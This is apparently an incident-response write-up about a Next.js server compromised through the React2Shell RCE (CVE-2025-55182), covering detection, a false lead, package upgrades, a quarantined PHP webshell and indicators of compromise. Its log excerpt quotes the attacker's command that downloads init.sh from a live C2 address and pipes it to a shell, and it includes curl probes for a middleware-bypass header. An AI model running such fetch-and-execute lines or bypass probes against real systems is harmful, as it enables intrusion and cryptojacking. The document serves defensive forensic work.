# Vector: Node/Next.js React Server Components RCE (CVE-2025-55182 "React2Shell")

Infection #8 on the repeat host. Found only because tier-3 execve tracing was already deployed;
six prior rounds of port/SSH/PG hardening could not have reached it.

## Why every earlier round missed it

| Round | Closed | Why it didn't stop #8 |
|---|---|---|
| #1–#2 | PG port + NOSUPERUSER | app talks to PG from inside; irrelevant |
| #3 | SSH key-only + rate limit | proven closed by log; irrelevant |
| #4–#6 | app ports, `-P INPUT DROP` | Next listens on `127.0.0.1:3001` only — **already** unreachable |
| #7 | Odoo `/web/database/manager` | different app entirely |

The Node app was never a *published port*. Traffic arrives on 443 → nginx → `proxy_pass
http://127.0.0.1:3001`. An external port sweep reports `3001: closed` and is telling the truth.
**Once only 22/80/443 answer, the remaining surface is whatever nginx proxies — enumerate
`proxy_pass` targets and audit each app, not each port.**

## Detection

### 1. execve ancestry (the decisive evidence)
```
[EXEC] 14:29:07 pid=1714295 comm=next-server (v1   path=/bin/sh
         P: next-server (v1(4058073)  GP: PM2 v7.0.3: God(3798726)  GGP: systemd(1)
[EXEC] 14:29:07 pid=1714299 comm=sh   path=/usr/bin/base64
[EXEC] 14:29:07 pid=1714303 comm=sh   path=/usr/bin/curl
!!!!! ALERT WRITABLE-DIR EXEC !!!!! 14:29:24  path=./sJoJvzVP  PARENT=sh GRAND=sh GREAT=sh
```
`next-server` spawning `/bin/sh` is the whole finding. A web server never does this uncompromised.
Note the miner's own chain is `sh → sh → sh` — useless on its own; you must walk back to the
`execve` where a *named service* first spawns a shell.

### 2. PM2 error log carries the payload verbatim
Higher-yield than the tracer for identifying the CVE, and it survives the tracer being absent:
```bash
grep -n "spawnSync\|execSync\|/bin/sh" /root/.pm2/logs/<app>-error-*.log | tail
```
```
syscall: 'spawnSync /bin/sh', path: '/bin/sh',
spawnargs: [ '-c',
  `((wget -q --no-check-certificate -O- http://193.32.162.73/d/<hex>/o/<id>/init.sh
    || curl -s -k http://193.32.162.73/.../init.sh
    || python3 -c "...urlopen('http://193.32.162.73/.../init.sh').read()") | sh) 2>&1 || true` ]
```
The log was **41 MB** — grep it, never `cat`. Lines are enormous (single-line object dumps);
pipe through `tr -s ' ' | cut -c1-400` to make them readable.

### 3. The signature line that names the CVE family
Immediately preceding the first `spawnSync`:
```
⨯ [TypeError: Invalid character in header content ["x-action-redirect"]] { code: 'ERR_INVALID_CHAR' }
⨯ [TypeError: Cannot read properties of undefined (reading 'u')] { digest: '...' }
```
`x-action-redirect` = **Server Actions / RSC**, not middleware. That distinction is the whole
diagnosis (see the false lead below).

### 4. Version confirmation
```bash
for p in react react-dom react-server-dom-webpack react-server-dom-turbopack; do
  printf "%-32s " "$p"; grep -m1 '"version"' /opt/<app>/node_modules/$p/package.json; done
ls -d /opt/<app>/app && echo "App Router"     # required for the vuln
```
Affected React: **19.0.0, 19.1.0, 19.1.1, 19.2.0**. Patched: react-dom 19.0.3 / 19.1.4 / 19.2.3.
Affected Next 15.x/16.x on App Router. Patched Next: 15.0.5, 15.1.9, 15.2.6, 15.3.6, 15.4.8,
15.5.7, 16.0.7.

Here: `vni_course` = Next 15.1.6 + react-dom **19.0.0** → vulnerable. Sibling app `vni-web` =
Next 15.5.19 + react-dom 19.2.7 → safe. **Audit every Node app on the host separately**; they
drift independently even under one PM2.

## The false lead — record it so the next round doesn't repeat it

First hypothesis was **CVE-2025-29927** (middleware bypass via `x-middleware-subrequest`), because
Next 15.1.6 + a `middleware.ts` fits. It was wrong, and the test that killed it took one call:
```bash
for v in middleware src/middleware middleware:middleware:middleware:middleware:middleware; do
  curl -s -o /dev/null -w "%{http_code}\n" http://127.0.0.1:3001/admin -H "x-middleware-subrequest: $v"
done
curl -s -o /dev/null -w "%{http_code}\n" http://127.0.0.1:3001/admin   # baseline
```
All `307` including baseline → bypass does not reproduce → hypothesis dead. **Test the exploit
against the app before proposing a mitigation for it.** The nginx header-stripping patch that had
already been applied was harmless but useless; say so plainly rather than letting it stand as "the fix".

Test on a route the middleware actually gates (check `config.matcher` in `middleware.ts`) — a route
outside the matcher returns the same code with and without the header and proves nothing either way.

## Ruling out a code-level backdoor

Before blaming a dependency CVE, confirm the app itself has no exec path and no injected file:
```bash
grep -rn "child_process\|execSync\|spawn(\|execFile" /opt/<app>/src /opt/<app>/app --exclude-dir=node_modules
grep -rl "<c2-ip>\|<payload-path-hash>" /opt/<app>/ 2>/dev/null
find /opt/<app> -newermt "<build-date>" -type f ! -path "*/node_modules/*" ! -path "*/.next/cache/*"
```
All empty here → the shell call came from framework code processing a request, not from app source
or a trojaned file. That is what promotes "dependency CVE" from guess to conclusion.

## Remediation order

1. **Block the C2** — `iptables -I OUTPUT -d <ip> -j DROP` + `/etc/hosts`. Instant, zero downtime,
   stops payload retrieval even if the RCE fires again.
2. **Upgrade the packages** — the only real fix: `next@>=15.1.9`, `react`/`react-dom@>=19.0.3`,
   rebuild, `pm2 restart`. ~1–2 min downtime.
3. **Stop running Node apps as root.** All three PM2 apps ran as root, so a request-triggered RCE
   was root RCE. A non-privileged user turns the next one into a contained annoyance.

Nginx header filtering does **not** mitigate this CVE. Do not present it as a layer of defence here.

### Executing the upgrade: let `npm audit` pick the version, not the advisory table

The operator asked for the root fix first (`fix gốc trước là được chứ`) — upgrade before C2 blocking
is the right call when downtime is approved, since blocking an IP the family rotates buys hours.

**The advisory's \"patched version\" is a floor, not a target.** Installing the exact patched version
from the advisory (`next@15.1.9`) produced npm's own contradiction on the install line:
```
npm WARN deprecated next@15.1.9: This version has a security vulnerability.
  Please upgrade to a patched version. See https://nextjs.org/blog/security-update-2025-12-11
```
Advisories are written at disclosure time; further CVEs land on the same branch afterwards. Take the
newest patch of the branch you are already on — minimal breaking-change risk, maximum fixes:
```bash
npm view next versions --json | python3 -c "
import json,sys; v=json.load(sys.stdin)
print([x for x in v if x.startswith('15.1.') and '-' not in x][-5:])"
# ['15.1.8','15.1.9','15.1.10','15.1.11','15.1.12']   -> take 15.1.12, not 15.5.x
```

**Verify by advisory disappearance, not by version number.** `npm audit` still reporting
`next: critical` after the upgrade is not a failed fix — enumerate *which* advisories remain:
```bash
npm audit --json | python3 -c "
import json,sys
n=json.load(sys.stdin)['vulnerabilities'].get('next',{})
for v in n.get('via',[]):
    if isinstance(v,dict): print(v['severity'],'|',v['title'][:70],'| range:',v.get('range'))"
```
Here CVE-2025-55182 (the RCE actually exploited) was **absent** from the list, while 15 unrelated
DoS/XSS/SSRF advisories requiring `15.5.21` remained. Report that split explicitly: the exploited
vector is closed; the residual items need a cross-minor upgrade the operator can schedule separately.
Do not chase a clean `npm audit` mid-incident — a minor-version jump risks breaking the app you just
restored.

**Shell gotcha:** `grep -viE "EBADENGINE|^npm WARN deprecated (?!next)"` fails —
`grep -E` is POSIX ERE and has no negative lookahead (`grep: warning: ? at start of expression`).
It silently degrades instead of erroring out. Filter npm noise with plain alternation or `grep -v`
chains.

**Verification sequence after `pm2 restart <app>`:**
```bash
pm2 jlist | python3 -c "import json,sys;[print(p['name'],p['pm2_env']['status'],p['pm2_env']['restart_time']) for p in json.load(sys.stdin)]"
tail -12 /root/.pm2/logs/<app>-out-*.log | grep -E 'Next.js|Ready'   # asserts the NEW version booted
curl -sk -o /dev/null -w '%{http_code}' https://<domain>/ ; https://<domain>/<gated-route>
```
The `▲ Next.js 15.1.12 ✓ Ready` line is the proof the rebuilt bundle is live — `package.json` alone
does not prove what the running process loaded. Confirm sibling PM2 apps still show `restarts=0`.

Backups worth taking before `npm install` (all cheap, all needed if the build breaks):
`package.json`, `package-lock.json`, and `tar czf … .next` (~24 MB).

## Bonus find: `git status` in the app dir surfaces attacker-dropped files

Taking a pre-upgrade backup incidentally exposed an implant that eight rounds of `/tmp`, cron,
systemd, and preload sweeps had all missed:
```bash
cd /opt/<app> && git status --porcelain
 M package-lock.json
?? prisma/migrations/20260729000000_add_user_model/
?? public/50e97TDN.php            # <-- 60 KB PHP file manager + terminal webshell
```
Deployed app directories are usually git checkouts, so **`??` untracked entries are a free
integrity check against the deployed tree** — no baseline hashing required. Run it in the first
recon call on every web-app host, alongside the `--dev=` and `list_db` greps.

The file predated the RCE by three weeks (mtime `Aug 5`, React2Shell hit `Aug 27`), i.e. evidence of
an **earlier, separate intrusion** that never produced a miner alert and so was never investigated.

**Assess exploitability before escalating — a webshell in the wrong runtime is inert.** Next.js
serves `public/` as static files, and the host had no PHP at all:
```bash
which php php-fpm || echo "no PHP"
grep -rn 'fastcgi\|\.php' /etc/nginx/sites-enabled/ /etc/nginx/nginx.conf
curl -sk https://<domain>/50e97TDN.php?open=1 | head -c 200   # returns raw <?php source = not executing
curl -skI https://<domain>/50e97TDN.php | grep -i content-type # application/x-httpd-php, served not run
```
Returning source instead of output is the proof. Still quarantine rather than delete — it is
forensic evidence of an unexplained access path:
```bash
mkdir -p /root/ioc && chmod 700 /root/ioc
mv /opt/<app>/public/<shell>.php /root/ioc/webshell_<name>.php.quarantine && chmod 600 /root/ioc/*
find /opt /var/www /home -type f -name "*.php" 2>/dev/null   # sweep for siblings
curl -sk -o /dev/null -w '%{http_code}\n' https://<domain>/<shell>.php?open=1   # expect 404
```
Report it as *a separate unexplained intrusion still open*, not as part of the round you just closed.
Naming the file's age is what makes that distinction land with the operator.

## IOCs

- C2: `193.32.162.73`, path shape `/d/<16-hex>/o/<5-char>/init.sh`
- Miner: `/tmp/<8 random chars>`, unlinked immediately, `PPid=1`, root
- Observed names this round: `ED4V1yHC`, `sJoJvzVP`, `s4gDcOvT`
- Prior rounds' C2 `0x1x2x3.top` / port 33333 did **not** reappear — the family rotates
  infrastructure between rounds; block by both IP and domain each time.
